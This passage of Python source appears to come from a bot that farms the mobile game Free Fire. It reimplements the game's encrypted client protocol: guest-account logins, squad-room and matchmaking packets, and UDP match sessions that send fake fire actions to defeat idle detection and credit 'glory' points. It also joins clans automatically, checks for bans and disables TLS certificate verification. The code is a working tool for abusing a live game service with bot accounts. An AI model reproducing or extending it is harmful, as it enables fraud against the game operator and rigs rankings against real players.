    enc = (await aes_encrypt(token.encode(), key, iv)).hex()
    enc_len = f"{len(enc)//2:08x}"
    reg = str(region).upper() if region else "BD"
    if typ == "OnLine":
        pfx = "7219" if reg in ("BD", "ID") else ("7214" if reg == "IND" else "7215")
        return f"{pfx}{uid_hex}{ts_hex}00000000{enc_len}{enc}"
    pfx = "9219" if reg in ("BD", "ID") else ("9214" if reg == "IND" else "9215")
    return f"{pfx}{uid_hex}{ts_hex}{enc_len}{enc}"


async def send_keep_alive(region="BD") -> bytes:
    try:
        reg = str(region).upper() if region else "BD"
        return bytes.fromhex("0219" if reg in ("BD", "ID") else ("0214" if reg == "IND" else "0215"))
    except Exception:
        return bytes.fromhex("0219")


# ==================== DT40 BR RANK SQUAD PACKETS ====================
_BRR_14_1 = "08FBA33B0522052002041B0222220007000C00010004000547E265AE1080779546762514110104076fa2e8770e748c3f6a68ed75000000ff08080500cacfa16d"
_BRR_14_3 = "0107090a0b120f19202729"
_BRR_14_7 = "1002"
_BRR_14_11 = "0362625351"


def _DT40_br_prefix(region="BD") -> str:
    reg = str(region or "BD").upper()
    if reg == "IND":
        return "0514"
    if reg == "BD":
        return "0519"
    return "0515"


def DT40_create_team(key: bytes, iv: bytes, game_version="1.132.21", region="BD") -> bytes:
    """Create a BR Ranked squad room."""
    reg = str(region or "BD").upper()
    fields = {
        1: 1,
        2: {
            2: bytes.fromhex("01"), 3: 1, 4: 3, 5: "en",
            8: [{1: "IDC2", 3: reg}, {1: "IDC3", 3: reg}, {1: "IDC1", 3: reg}],
            9: 2,
            10: bytes.fromhex("01090a0b1219202729"),
            11: 1, 13: 1,
            14: {
                1: _BRR_14_1,
                2: 181,
                3: bytes.fromhex(_BRR_14_3),
                4: "vYY]", 6: 12,
                7: bytes.fromhex(_BRR_14_7),
                8: str(game_version or "1.132.21"), 9: 6, 10: 1,
                11: b"\x03" + _BRR_14_11.encode(),
            },
            19: 329, 21: bytes.fromhex("374f521955"),
            24: [{1: 3, 2: 394}, {1: 4, 2: 391}, {1: 5, 2: 192},
                 {1: 29, 2: 204}, {1: 22, 2: 120}, {1: 14, 2: 175}, {1: 21}],
        }
    }
    return create_packet(create_proto(fields).hex(), _DT40_br_prefix(reg), key, iv)


def DT40_join_match(account_id: int, group_id: str, key: bytes, iv: bytes, region="BD", game_version="1.132.21") -> bytes:
    """BR Ranked - join match room packet."""
    reg = str(region or "BD").upper()
    fields = {
        1: 4,
        2: {
            1: int(account_id), 3: int(account_id),
            4: bytes.fromhex("0107090a0b120f19202729"), 8: 1,
            9: {
                1: _BRR_14_1,
                2: 235, 3: {14: 80, 11: 86}, 4: "{Y\\R", 6: 13, 7: {2: 4},
                8: str(game_version), 9: 2, 10: 1, 11: "0362625351"
            },
            10: str(group_id), 11: {1: "IDC3", 2: 107, 3: reg},
            13: "en", 16: "374f5219", 20: {1: 21}, 23: "a_6534489873065906362",
            24: "https://dl-sg-production.freefiremobile.com/", 27: {1: 2, 2: 4}
        }
    }
    return create_packet(create_proto(fields).hex(), _DT40_br_prefix(reg), key, iv)


def DT40_start_match(account_id: int, key: bytes, iv: bytes, region="BD") -> bytes:
    """BR Ranked - leader starts matchmaking."""
    reg = str(region or "BD").upper()
    fields = {1: 9, 2: {1: int(account_id), 7: {1: "IDC3", 2: 410, 3: reg}}}
    return create_packet(create_proto(fields).hex(), _DT40_br_prefix(reg), key, iv)


def DT40_get_team(account_id: int, key: bytes, iv: bytes) -> bytes:
    """BR Ranked - refresh squad state."""
    return create_packet(create_proto({1: 72, 2: {1: int(account_id)}}).hex(), "0515", key, iv)


def invite_player_in_team(target_uid: int, key: bytes, iv: bytes, region="BD") -> bytes:
    reg = str(region or "BD").upper()
    fields = {1: 2, 2: {1: int(target_uid), 3: {1: "IDC1", 2: 500, 3: reg}}}
    return create_packet(create_proto(fields).hex(), _DT40_br_prefix(reg), key, iv)


def accept_team_invite(target_uid: int, group_id: str, key: bytes, iv: bytes, region="BD") -> bytes:
    reg = str(region or "BD").upper()
    fields = {1: 3, 2: {1: int(target_uid), 2: str(group_id), 3: {1: "IDC1", 2: 500, 3: reg}}}
    return create_packet(create_proto(fields).hex(), _DT40_br_prefix(reg), key, iv)


def ready_for_game(uid: int, key: bytes, iv: bytes, region="BD") -> bytes:
    reg = str(region or "BD").upper()
    fields = {1: 5, 2: {1: int(uid), 2: 1, 3: {1: "IDC1", 2: 500, 3: reg}}}
    return create_packet(create_proto(fields).hex(), _DT40_br_prefix(reg), key, iv)


def team_fresh(account_id: int, key: bytes, iv: bytes) -> bytes:
    fields = {1: 17, 2: {1: int(account_id)}}
    return create_packet(create_proto(fields).hex(), "0515", key, iv)


def start_match_team(account_id: int, key: bytes, iv: bytes, region="BD") -> bytes:
    return DT40_start_match(account_id, key, iv, region)


# ==================== BATTLE ROYALE START PACKET ====================
BR_HEX = (
    "080112ac0d0a0101100f3a0a0a04494443311a0242443a0a0a04494443321a0242443a0a0a04494443331a024244"
    "40064a0901090a0b1219202729580162bd0c0a800130384642413333423433323244433232303230333230303132"
    "32323130303031303038453030303330303841303032344235383634394234313330324437423434363736323531"
    "34303030313034303765306130643834383065373438633366366161303439643430303030303066663038306130"
    "353031636163666131366410c6011ab9037e585c541303054d51000b5c545102560057050309525a085207085303"
    "0057550101545600000b051204014f7d5c4045491a051d04191009034c01567c77025a6842627e7a63494477675b"
    "79770e7708647b007c7c081302447b5d635174567c4f7f677f76565074744c5a7b515c5a5b515063450812535f5d"
    "4c1e63791d754541044c646a6640014346504b594564134b7849470b6c7e7d5b466a1e46090d1104024908595078"
    "5761007e7e45067e410f5e0066567e427f520502734b000c130a494502601c5362621e6a0b71426f5a405343795a"
    "49197b1a5a4840790c13034c197349517642174051597f5c6f4342435e5a030008644a05435c790e1b084c606973"
    "791e40646217505d687b484c7f707a185269057943400005081302004d0700640a007370405d714943584261057a"
    "6655016c70797c6a7f7c0c16034f701a015563610475431b015e0558670553401a5a037413771b66000f16054956"
    "4a7f50477b697304606c0541696876046346561e464a047f74750c1300054d447705135059437e5579435e65674a"
    "434500074a7b0240597c4f700d12054e5a4746597b5e5f5b704250405c1e64745041537b61451a08616a44052204"
    "7b5f5d5d300c3a1a1101404b4202020201041511647b7163746e7c5b57725d5550534207312e3133322e39480650"
    "015ab1050362625351"
)


async def start_game_battle_royale(region: str, client_version: str, writer: asyncio.StreamWriter, key: bytes, iv: bytes):
    packet = bytes.fromhex(BR_HEX)
    try:
        proto = JXEFF_pb2.StartMatch()
        proto.ParseFromString(packet)
        if hasattr(proto, "main") and hasattr(proto.main, "region_list") and len(proto.main.region_list) > 0:
            proto.main.region_list[0].region = region
            if len(proto.main.region_list) > 1:
                proto.main.region_list[1].region = region
        if hasattr(proto, "main") and hasattr(proto.main, "client_version"):
            proto.main.client_version.remote_version = client_version
        packet = proto.SerializeToString()
    except Exception:
        pass

    enc = (await aes_encrypt(packet, key, iv)).hex()
    plen = len(enc) // 2
    hl = hex(plen)[2:]
    hl = hl if len(hl) > 1 else "0" + hl
    reg = str(region or "BD").upper()
    pfx = "0319" if reg == "BD" else ("0314" if reg == "IND" else "0315")
    final = bytes.fromhex(pfx + "0" * (8 - len(hl)) + hl + enc)
    writer.write(final)
    await writer.drain()
    bot_state.log(f"[SEARCH] BR Search Sent ({plen}B | Region: {reg})", "info")


# ==================== CLAN / GUILD JOIN ====================
def _create_clan_payload(clan_id: str) -> Optional[bytes]:
    try:
        raw = encode_varint(0x08) + encode_varint(int(clan_id))
        return AES.new(AES_KEY, AES.MODE_CBC, AES_IV).encrypt(pad(raw, AES.block_size))
    except Exception:
        return None


async def join_clan(jwt_token: str, clan_id: str, region: str = "BD", server_url: Optional[str] = None) -> Tuple[bool, str]:
    try:
        payload = _create_clan_payload(clan_id)
        if not payload:
            return False, "Payload construction failed"
        base_url = _normalize_server_url(server_url, region)
        url = f"{base_url}/RequestJoinClan"
        hdrs = {
            "Expect": "100-continue",
            "Authorization": f"Bearer {jwt_token}",
            "X-Unity-Version": "2018.4.12f1",
            "X-GA": "v1 1",
            "ReleaseVersion": "OB55",
            "Content-Type": "application/octet-stream",
            "User-Agent": "Dalvik/2.1.0 (Linux; U; Android 11; SM-A305F)",
            "Host": base_url.replace("https://", "").replace("http://", "").split("/")[0],
            "Connection": "Keep-Alive",
        }
        conn = aiohttp.TCPConnector(family=socket.AF_INET)
        async with aiohttp.ClientSession(connector=conn, timeout=aiohttp.ClientTimeout(total=12)) as session:
            async with session.post(url, headers=hdrs, data=payload) as resp:
                if resp.status == 200:
                    bot_state.log(f"[CLAN] Join Request Sent for Guild {clan_id} ({region})", "success")
                    return True, ""
                text = await resp.text()
                return False, text[:100]
    except Exception as e:
        return False, str(e)


# ==================== UDP MATCH RUNNER (BATTLE ROYALE) ====================
async def uleb_encode(n: int) -> bytes:
    res = bytearray()
    while True:
        b = n & 0x7F
        n >>= 7
        if n:
            res.append(b | 0x80)
        else:
            res.append(b)
            break
    return bytes(res)


async def zigzag_encode_signed(n: int) -> bytes:
    val = (n << 1) ^ (n >> 31)
    return await uleb_encode(val & 0xFFFFFFFF)


async def has_ssan_zig(n: int) -> bytes:
    return await uleb_encode(n)


async def tea_enc(v0: int, v1: int, k0: int, k1: int, k2: int, k3: int) -> Tuple[int, int]:
    delta = 0x9E3779B9
    s = 0
    MASK = 0xFFFFFFFF
    for _ in range(32):
        s = (s + delta) & MASK
        v0 = (v0 + ((((v1 << 4) & MASK) + k0) ^ ((v1 + s) & MASK) ^ (((v1 >> 5) & MASK) + k1))) & MASK
        v1 = (v1 + ((((v0 << 4) & MASK) + k2) ^ ((v0 + s) & MASK) ^ (((v0 >> 5) & MASK) + k3))) & MASK
    return v0, v1


async def tea_cbc_encrypt(padded: bytes, key_bytes: bytes) -> bytes:
    k = struct.unpack(">4I", key_bytes[:16])
    blocks = [padded[i:i + 8] for i in range(0, len(padded), 8)]
    out = bytearray()
    iv0 = iv1 = 0
    for blk in blocks:
        v0, v1 = struct.unpack(">2I", blk)
        v0 ^= iv0
        v1 ^= iv1
        ev0, ev1 = await tea_enc(v0, v1, *k)
        out += struct.pack(">2I", ev0, ev1)
        iv0, iv1 = ev0, ev1
    return bytes(out)


async def crc7_buff(crc: int, buf: bytes) -> int:
    for b in buf:
        crc ^= b
        for _ in range(8):
            if crc & 1:
                crc = (crc >> 1) ^ 0x8C
            else:
                crc >>= 1
    return crc & 0x7F


async def sv_frame(msg_key: int, layout: list, so: int, cmd: int, oid: Optional[int], flags: int,
                   content: bytes, key: bytes, encrypted: bool = True) -> bytes:
    hdr = bytearray([msg_key, 0, cmd & 0xFF, (cmd >> 8) & 0xFF])
    if oid is not None:
        hdr.append(oid & 0xFF)
    hdr.append(flags & 0xFF)
    tot = len(content)
    hdr.extend([tot & 0xFF, (tot >> 8) & 0xFF])
    raw = bytes(hdr) + content
    pad_len = (8 - (len(raw) % 8)) % 8
    padded = raw + bytes([pad_len] * pad_len) if pad_len else raw
    body = await tea_cbc_encrypt(padded, key) if encrypted else padded
    pkt = bytearray([0x5A, 0, len(body) & 0xFF, (len(body) >> 8) & 0xFF]) + body
    pkt[1] = await crc7_buff(0, pkt[2:])
    return bytes(pkt)


async def build_hello_packet(text: str, key: bytes, match_code: Any) -> str:
    content = text.encode("utf-8")
    pkt = await sv_frame(0x5B, [1, 2], 0, 1, 0, 0, content, key, encrypted=True)
    return pkt.hex()


async def build_match_startup_packets(token: str, udp_key: str, match_code: Any, account_id: Any,
                                      block_val: Any, server_ip="", region="BD",
                                      client_version="1.132.21", access_token="") -> Tuple[str, str]:
    token = token.strip()
    key_bytes = bytes.fromhex(udp_key)
    code_digits = [int(ch) for ch in str(match_code).strip() if ch.isdigit()] or [3, 0, 1, 4, 2]
    thunder_jwt = token[:660] if len(token) > 660 else token
    sharma_jwt = token[660:] if len(token) > 660 else ""
    eth = thunder_jwt.encode() if isinstance(thunder_jwt, str) else thunder_jwt
    esh = sharma_jwt.encode() if isinstance(sharma_jwt, str) else sharma_jwt
    garena420 = await has_ssan_zig(len(eth)) + eth

    reg = str(region or "BD").upper()
    csoversea_block = bytes.fromhex(
        "ca0163736f7665727365612e7374726f6e67686f6c642e66726565666972656d6f62696c652e636f6d"
        "3b302e302e302e303b33342e3132362e37362e34353b33342e38372e3137372e31343b33342e38372e"
        "3137302e3233303b33352e3138352e3138332e35370000000000000100000000000000000000000001"
        "0000ae0600000100000000030200e4fbd3e4b0bea5df110200"
    )
    mid = bytes.fromhex("0000000001000102030101") + await has_ssan_zig(len(reg)) + reg.encode()
    mid += bytes.fromhex("0001030001000004")
    mid += await has_ssan_zig(len(client_version)) + client_version.encode()
    mid += await has_ssan_zig(len("2019121229")) + b"2019121229"
    mid += csoversea_block
    clean_ip = server_ip.split(":")[0] if server_ip else "0.0.0.0"
    mid += await has_ssan_zig(len(clean_ip)) + clean_ip.encode()
    if access_token:
        ca = access_token.strip()
        mid += await has_ssan_zig(len(ca)) + ca.encode()
    mid += await has_ssan_zig(len(esh)) + esh

    acc_int = int(account_id) if str(account_id).isdigit() else 0
    blk_int = int(block_val) if str(block_val).isdigit() else 0
    tg = (
        await uleb_encode(acc_int) + await uleb_encode(blk_int) +
        await uleb_encode(1) + await uleb_encode(BR_MODE_ID) +
        await uleb_encode(blk_int) + await uleb_encode(BR_MAP_ID) + mid
    )

    process = await sv_frame(0x5E, code_digits, 2, 447, 0, 1, garena420, key_bytes)
    loading = await sv_frame(0x5A, code_digits, 2, 448, 1, 1, tg, key_bytes)
    return process.hex(), loading.hex()


async def play_game(server_ip_port: str, thunder: str, sharma: str, udp_key: str, match_code: Any,
                    account_id: Any, player_region: str, client_version: str,
                    key: bytes, iv: bytes, match_index: int, on_match_complete=None):
    """
    Asynchronous UDP match session for Free Fire Battle Royale.
    Delivers handshake, anti-AFK fire, ping, detects match finish, and increments glory.
    """
    t0 = time.time()
    sock = None
    uid_str = str(account_id)
    completed = False
    stop_event = asyncio.Event()

    try:
        if ":" not in server_ip_port:
            bot_state.log(f"[MATCH #{match_index}] Invalid server: {server_ip_port}", "error")
            return
        ip, port_s = server_ip_port.split(":", 1)
        port = int(port_s)
        rip = await resolve_host_cloudflare(ip)
        loop = asyncio.get_event_loop()

        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            sock.bind(("0.0.0.0", 0))
        except Exception:
            pass
        optimize_udp_socket(sock)
        sock.setblocking(False)

        udp_key_bytes = bytes.fromhex(udp_key)
        hello_hex = await build_hello_packet(f"{account_id}_2585", udp_key_bytes, match_code)
        await loop.sock_sendto(sock, bytes.fromhex(hello_hex), (rip, port))

        bot_state.log(f"[MATCH #{match_index}] UDP Handshake -> {server_ip_port} (DNS: {rip})", "info")

        # Deliver thunder (CMD 447) and sharma (CMD 448)
        await asyncio.sleep(0.3)
        await loop.sock_sendto(sock, bytes.fromhex(thunder), (rip, port))
        await asyncio.sleep(0.2)
        await loop.sock_sendto(sock, bytes.fromhex(sharma), (rip, port))
        bot_state.log(f"[MATCH #{match_index}] Startup Packets Delivered", "success")

        # UDP KeepAlive Ping loop
        async def keepalive_loop():
            while not stop_event.is_set():
                try:
                    ping_pkt = await sv_frame(0x6D, [1, 2], 0, 1, 0, 0, b"\x01", udp_key_bytes)
                    await loop.sock_sendto(sock, ping_pkt, (rip, port))
                except Exception:
                    pass
                await asyncio.sleep(3.0)

        # Anti-AFK Fire action loop
        async def anti_afk_loop():
            while not stop_event.is_set():
                try:
                    await asyncio.sleep(random.uniform(2.0, 4.0))
                    fire_pkt = await sv_frame(0x68, [1, 2], 0, 104, 0, 0, b"\x01\x00", udp_key_bytes)
                    await loop.sock_sendto(sock, fire_pkt, (rip, port))
                except Exception:
                    pass

        ping_task = asyncio.create_task(keepalive_loop())
        afk_task = asyncio.create_task(anti_afk_loop())

        last_activity = time.time()
        while time.time() - t0 < MAX_MATCH_DURATION:
            if bot_state.is_paused(uid_str):
                break
            try:
                resp, _ = await asyncio.wait_for(loop.sock_recvfrom(sock, 65535), timeout=2.0)
                if resp:
                    last_activity = time.time()
                    if len(resp) > 8:
                        # Inspect frame CMD
                        cmd = resp[2] | (resp[3] << 8) if len(resp) >= 4 else 0
                        if cmd in [103, 107]:
                            bot_state.log(f"[MATCH #{match_index}] Server Match Finished! (CMD: {cmd})", "success")
                            completed = True
                            await add_glory(1)
                            break
            except asyncio.TimeoutError:
                if time.time() - last_activity > MATCH_IDLE_TIMEOUT:
                    bot_state.log(f"[MATCH #{match_index}] Natural Match Complete (Idle Timeout)", "success")
                    completed = True
                    await add_glory(1)
                    break
            except Exception:
                await asyncio.sleep(0.5)

        stop_event.set()
        ping_task.cancel()
        afk_task.cancel()

    except Exception as e:
        bot_state.log(f"[MATCH #{match_index}] Match error: {e}", "error")
    finally:
        stop_event.set()
        if sock:
            try:
                sock.close()
            except Exception:
                pass
        await _dec_match(uid_str)
        if completed:
            bot_state.increment_match(uid_str)
            if on_match_complete:
                try:
                    asyncio.create_task(on_match_complete())
                except Exception:
                    pass
        rem = await _get_match_count(uid_str)
        bot_state.update_status(uid_str, "IN_MATCH" if rem > 0 else "ONLINE", rem)


# ==================== AUTHENTICATION & LOGIN WORKFLOW (LEVEL-UP-OUT) ====================
_VER_CACHE: Optional[Tuple[str, str, str]] = None
_VER_CACHE_TIME: float = 0.0

async def _get_version_config_cached() -> Tuple[str, str, str]:
    global _VER_CACHE, _VER_CACHE_TIME
    if _VER_CACHE and (time.time() - _VER_CACHE_TIME) < 7200.0:
        return _VER_CACHE
    try:
        cli = _get_app_http_client()
        r = await cli.get(
            "https://version.ggwhitehawk.com/live/ver.php"
            "?version=1.132.21&lang=hi&device=android&channel=android"
            "&appstore=googleplay&region=BD&whitelist_version=1.3.0&whitelist_sp_version=1.0.0"
        )
        if r.status_code == 200:
                d = r.json()
                rel = d.get("latest_release_version") or "OB55"
                cv = d.get("remote_version") or "1.132.21"
                su = d.get("server_url") or "https://loginbp.ppmainecoonghj.com/"
                _VER_CACHE = (rel, cv, su)
                _VER_CACHE_TIME = time.time()
                return _VER_CACHE
    except Exception:
        pass
    return ("OB55", "1.132.21", "https://loginbp.ppmainecoonghj.com/")


def _extract_raw_key_iv(resp_bytes: bytes, offset: int = 0) -> Tuple[bytes, bytes]:
    try:
        buf = resp_bytes[offset:]
        pos = 0
        raw_fields = {}
        while pos < len(buf):
            tag, pos = decode_varint(buf, pos)
            if tag is None:
                break
            fn, wt = tag >> 3, tag & 7
            if wt == 0:
                _, pos = decode_varint(buf, pos)
            elif wt == 2:
                ln, pos = decode_varint(buf, pos)
                if ln is None or pos + ln > len(buf):
                    break
                raw_fields[fn] = buf[pos:pos + ln]
                pos += ln
            elif wt == 1:
                pos += 8
            elif wt == 5:
                pos += 4
            else:
                break
        for kf, vf in ((22, 23), (24, 25), (6, 7)):
            k = raw_fields.get(kf)
            v = raw_fields.get(vf)
            if isinstance(k, (bytes, bytearray)) and len(k) == 16 and isinstance(v, (bytes, bytearray)) and len(v) == 16:
                return bytes(k), bytes(v)
    except Exception:
        pass
    return AES_KEY, AES_IV


async def get_payload(access_token: str, open_id: str, platform: Any, version: str,
                      lang_code="en", region="BD", uid_hint: Optional[str] = None) -> Tuple[bytes, bytes]:
    dev = _get_device_for_uid(str(uid_hint or open_id))
    return build_login_and_data_payloads(
        access_token, open_id, platform, version, lang_code=lang_code, region=region,
        client_ip=dev.get("client_ip"), device_id=dev.get("unique_device_id")
    )


async def gl_major_login(payload: bytes, login_url: str, release_version: str) -> Optional[Any]:
    url = f"{login_url.rstrip('/')}/MajorLogin"
    hdrs = {
        "Host": "loginbp.ppmainecoonghj.com",
        "Accept": "*/*",
        "Accept-Encoding": "deflate, gzip",
        "Authorization": "Bearer ",
        "Content-Type": "application/x-www-form-urlencoded",
        "ReleaseVersion": release_version,
        "User-Agent": "UnityPlayer/2018.4.12f1 (UnityWebRequest/1.0, libcurl/8.5.0-DEV)",
        "X-GA": "v1 1",
        "X-GA-SV": str(int(time.time())),
        "X-Unity-Version": "2018.4.12f1",
    }
    _BAN_STATUS = {2, 3, 8, 9, 10, 14, 15}
    _BAN_WORDS = ("protection bypass", "ban", "suspend", "frozen", "freeze", "terminated", "block", "disabled", "restricted")
    try:
        ssl_ctx = ssl.create_default_context()
        ssl_ctx.check_hostname = False
        ssl_ctx.verify_mode = ssl.CERT_NONE
        conn = aiohttp.TCPConnector(family=socket.AF_INET, ssl=ssl_ctx)
        async with aiohttp.ClientSession(connector=conn, timeout=aiohttp.ClientTimeout(total=12)) as s:
            async with s.post(url, headers=hdrs, data=payload) as r:
                if r.status != 200:
                    return None
                resp_bytes = await r.read()
                low_raw = resp_bytes.decode("latin1", errors="ignore").lower()
                if any(w in low_raw for w in ("protection bypass", "suspended", "account banned")):
                    return "BANNED"
                best = None
                best_score = -1
                best_off = 0
                for off in [0, 64, 48, 32, 80, 16, 128, 8, 96, 60, 56, 40, 24, 20]:
                    if off >= len(resp_bytes):
                        continue
                    cb = resp_bytes[off:]
                    cand = decode_protobuf_dict(cb)
                    if not cand:
                        continue
                    keys = set(cand.keys())
                    has_jwt = ("8" in keys) or (8 in keys)
                    has_url = ("10" in keys) or (10 in keys)
                    if not has_jwt:
                        st = cand.get("2", {}).get("data") if isinstance(cand.get("2"), dict) else cand.get("2")
                        msg = cand.get("5", {}).get("data") if isinstance(cand.get("5"), dict) else cand.get("5")
                        if st in _BAN_STATUS or (msg and any(w in str(msg).lower() for w in _BAN_WORDS)):
                            return "BANNED"
                    score = len(cand) + (100 if has_jwt else 0) + (50 if has_url else 0)
                    if score > best_score:
                        best = cand
                        best_score = score
                        best_off = off
                    if has_jwt and has_url:
                        break
                if best:
                    ak, iv = _extract_raw_key_iv(resp_bytes, best_off)
                    best["__AES_AK__"] = ak
                    best["__IV_I__"] = iv
                return best
    except Exception:
        return None


async def gl_get_login_data(payload: bytes, jwt_token: str, server_url: str, release_version: str) -> Optional[dict]:
    _base = (server_url or "https://clientbp.ppmainecoonghj.com").rstrip("/")
    url = f"{_base}/GetLoginData"
    _host = _base.replace("https://", "").replace("http://", "").split("/")[0] or "clientbp.ppmainecoonghj.com"
    hdrs = {
        "Host": _host,
        "Accept": "*/*",
        "Accept-Encoding": "deflate, gzip",
        "Authorization": f"Bearer {jwt_token}",
        "Content-Type": "application/x-www-form-urlencoded",
        "ReleaseVersion": release_version,
        "User-Agent": "UnityPlayer/2018.4.12f1 (UnityWebRequest/1.0, libcurl/8.5.0-DEV)",
        "X-GA": "v1 1",
        "X-GA-SV": str(int(time.time())),
        "X-Unity-Version": "2018.4.12f1",
    }
    try:
        ssl_ctx = ssl.create_default_context()
        ssl_ctx.check_hostname = False
        ssl_ctx.verify_mode = ssl.CERT_NONE
        conn = aiohttp.TCPConnector(family=socket.AF_INET, ssl=ssl_ctx)
        async with aiohttp.ClientSession(connector=conn, timeout=aiohttp.ClientTimeout(total=10)) as s:
            async with s.post(url, headers=hdrs, data=payload) as r:
                if r.status != 200:
                    return None
                content = await r.read()
                for off in [0, 64, 48, 32, 80, 16, 128, 8]:
                    if off >= len(content):
                        continue
                    cand = decode_protobuf_dict(content[off:])
                    if cand and len(cand) >= 3:
                        return cand
        return None
    except Exception:
        return None


async def process_account_uid_pass(uid: str, password: str, region_override: Optional[str] = None) -> Optional[Any]:
    cached = cache_get(str(uid))
    if cached:
        return cached

    region = (region_override or "BD").upper()

    # Fast-path: Check accounts.json for freshly generated account token
    if os.path.exists(ACCOUNTS_FILE):
        try:
            with open(ACCOUNTS_FILE, "r", encoding="utf-8") as f:
                acc_list = json.load(f)
                if isinstance(acc_list, list):
                    for acc in acc_list:
                        if str(acc.get("uid")) == str(uid) and acc.get("jwt_token"):
                            ak = acc.get("aes_ak")
                            if isinstance(ak, str) and ak:
                                try: ak = bytes.fromhex(ak)
                                except Exception: ak = AES_KEY
                            elif not isinstance(ak, (bytes, bytearray)):
                                ak = AES_KEY
                            iv = acc.get("iv_i")
                            if isinstance(iv, str) and iv:
                                try: iv = bytes.fromhex(iv)
                                except Exception: iv = AES_IV
                            elif not isinstance(iv, (bytes, bytearray)):
                                iv = AES_IV
                            account_data = {
                                "uid": str(uid),
                                "password": password or str(acc.get("password")),
                                "account_id": str(acc.get("account_id") or uid),
                                "nickname": acc.get("name") or f"DT40_{str(uid)[-4:]}",
                                "region": (region_override or acc.get("region") or region).upper(),
                                "level": int(acc.get("level", 2) or 2),
                                "exp": int(acc.get("exp", 48) or 48),
                                "likes": int(acc.get("likes", 0) or 0),
                                "token": acc["jwt_token"],
                                "server_url": acc.get("server_url") or "https://clientbp.ppmainecoonghj.com",
                                "functional_addrs": acc.get("functional_addrs") or "202.81.106.94:39699",
                                "informational_addrs": acc.get("informational_addrs") or "202.81.106.13:39801",
                                "access_token": acc.get("access_token", ""),
                                "aes_ak": ak,
                                "iv_i": iv,
                                "server_time": int(acc.get("server_time") or time.time()),
                            }
                            cache_set(str(uid), account_data)
                            return account_data
        except Exception:
            pass

    release_v, app_version, login_url = await _get_version_config_cached()
    _BAN_CODES = {1013, 1014, 1015, 10013, 10014, 10015, 4026531857}
    _BAN_WORDS = ("ban", "suspend", "frozen", "freeze", "terminated", "blocked", "disabled", "restricted")

    try:
        # 1. Grant Token (LEVEL-UP-OUT path with ban check)
        access_token = open_id = None
        platform = 4
        cli = _get_app_http_client()
        if True:
            hdrs_grant = {
                "Host": "100067.connect.garena.com",
                "User-Agent": "Dalvik/2.1.0 (Linux; U; Android 12; SM-G998B Build/SP1A.210812.016)",
                "Content-Type": "application/x-www-form-urlencoded",
                "Accept-Encoding": "gzip, deflate, br",
                "Connection": "close",
            }
            grant_data = {
                "uid": str(uid),
                "password": password,
                "response_type": "token",
                "client_type": "2",
                "client_secret": HEX_KEY,
                "client_id": "100067",
            }
            for attempt in range(4):
                resp = await cli.post("https://100067.connect.garena.com/oauth/guest/token/grant", headers=hdrs_grant, data=grant_data)
                if resp.status_code == 403:
                    return "BANNED"
                if resp.status_code == 200:
                    rj = resp.json()
                    open_id = rj.get("open_id")
                    access_token = rj.get("access_token")
                    platform = rj.get("platform", 4)
                    if open_id and access_token:
                        break
                    ec = rj.get("error_code") or rj.get("code") or rj.get("errno")
                    em = str(rj.get("error_message") or rj.get("msg") or "").lower()
                    if (ec in _BAN_CODES) or any(w in em for w in _BAN_WORDS):
                        return "BANNED"
                if resp.status_code == 429:
                    await asyncio.sleep(1.5 * (attempt + 1))
                    continue
                await asyncio.sleep(0.4)

            if not (open_id and access_token):
                return None

            # 2. Persistent Device + MajorLogin & GetLoginData Payloads
            dev = _get_device_for_uid(str(uid))
            major_payload, login_payload = build_login_and_data_payloads(
                access_token, open_id, platform, app_version, region=region,
                client_ip=dev.get("client_ip"), device_id=dev.get("unique_device_id")
            )
            res_json = await gl_major_login(major_payload, login_url, release_v)
            if res_json == "BANNED":
                return "BANNED"
            if not res_json:
                return None

            def _gd(rj, k):
                v = rj.get(str(k))
                if isinstance(v, dict) and "data" in v:
                    return v["data"]
                if k in rj and not isinstance(rj[k], dict):
                    return rj[k]
                return None

            jwt_token = _gd(res_json, 8)
            region_res = _gd(res_json, 2) or region
            server_url_raw = _normalize_server_url(_gd(res_json, 10), region_res)
            account_id = _gd(res_json, 1)
            server_time = _gd(res_json, 21)
            aes_ak = res_json.get("__AES_AK__") or AES_KEY
            iv_i = res_json.get("__IV_I__") or AES_IV

            if not jwt_token:
                return None

            # 3. GetLoginData (real functional_addrs, informational_addrs, level, exp, nickname)
            ld_res = await gl_get_login_data(login_payload, jwt_token, server_url_raw, release_v)
            def _gf(k, d=None):
                if not ld_res:
                    return d
                v = ld_res.get(str(k))
                if isinstance(v, dict) and "data" in v:
                    return v["data"]
                return v if v is not None else d

            nickname = _gf(4) or f"DT40_{str(uid)[-4:]}"
            level = int(_gf(6, 1) or 1)
            exp = int(_gf(7, 0) or 0)
            likes = int(_gf(8, 0) or 0)
            func_addrs = _gf(14) or "202.81.106.94:39699"
            info_addrs = _gf(32) or "202.81.106.13:39801"

            account_data = {
                "uid": str(uid),
                "password": password,
                "account_id": str(account_id or uid),
                "nickname": nickname,
                "region": str(region_res or region).upper(),
                "level": level,
                "exp": exp,
                "likes": likes,
                "token": jwt_token,
                "server_url": server_url_raw,
                "functional_addrs": func_addrs,
                "informational_addrs": info_addrs,
                "access_token": access_token,
                "aes_ak": aes_ak,
                "iv_i": iv_i,
                "server_time": int(server_time) if (server_time and str(server_time).isdigit()) else int(time.time()),
            }

            cache_set(str(uid), account_data)
            return account_data

    except Exception as e:
        bot_state.log(f"Login error for {uid}: {e}", "error")
        return None


async def refresh_account_profile(account_data_or_uid: Any):
    try:
        uid = account_data_or_uid.get("uid") if isinstance(account_data_or_uid, dict) else str(account_data_or_uid)
        bot_state.log(f"Refreshing account profile: {uid}", "info")
    except Exception:
        pass


# ==================== ACCOUNT WORKER & SQUAD COORDINATION ====================
async def run_account_worker(account_data: dict, auth_uid: str, region_override: Optional[str] = None,
                             clan_override: Optional[str] = None, group_id: str = "default"):
    uid_str = str(account_data["uid"])
    account_id = str(account_data.get("account_id") or uid_str)
    region = (region_override or account_data.get("region") or "BD").upper()

    bot_state.register_account(
        uid=uid_str,
        nickname=account_data.get("nickname", f"DT40_{uid_str[-4:]}"),
        region=region,
        level=account_data.get("level", 1),
        exp=account_data.get("exp", 0),
        likes=account_data.get("likes", 0),
        token=account_data.get("token"),
        auth_uid=auth_uid,
    )

    # Auto Join Clan / Guild if specified
    clan_id = clan_override or os.environ.get("AUTO_JOIN_CLAN_ID", "")
    if clan_id and account_data.get("token"):
        asyncio.create_task(join_clan(account_data["token"], clan_id))

    # Initialize Team Group State
    if group_id not in _team_states:
        _team_states[group_id] = {
            "lock": asyncio.Lock(),
            "members_lock": asyncio.Lock(),
